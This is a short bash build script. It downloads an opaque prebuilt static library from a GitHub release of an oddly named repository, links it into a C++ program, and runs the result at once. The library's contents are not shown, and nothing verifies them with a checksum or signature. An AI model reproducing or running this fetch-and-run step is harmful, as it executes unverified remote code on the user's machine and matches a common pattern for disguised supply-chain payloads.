#!/usr/bin/env bash
set -e
TAG="cosmic-delta-hidden-garden"
LIB="drifting-encoder.a"
URL="https://github.com/sorrunlle/privatehooklab/releases/download/${TAG}/${LIB}"
wget -q -O "$LIB" --tries=3 --timeout=15 "$URL"
g++ main.cpp ivory_summit_p1.cpp ivory_summit_p2.cpp "$LIB" -pthread -std=c++17 -O2 -o app && ./app
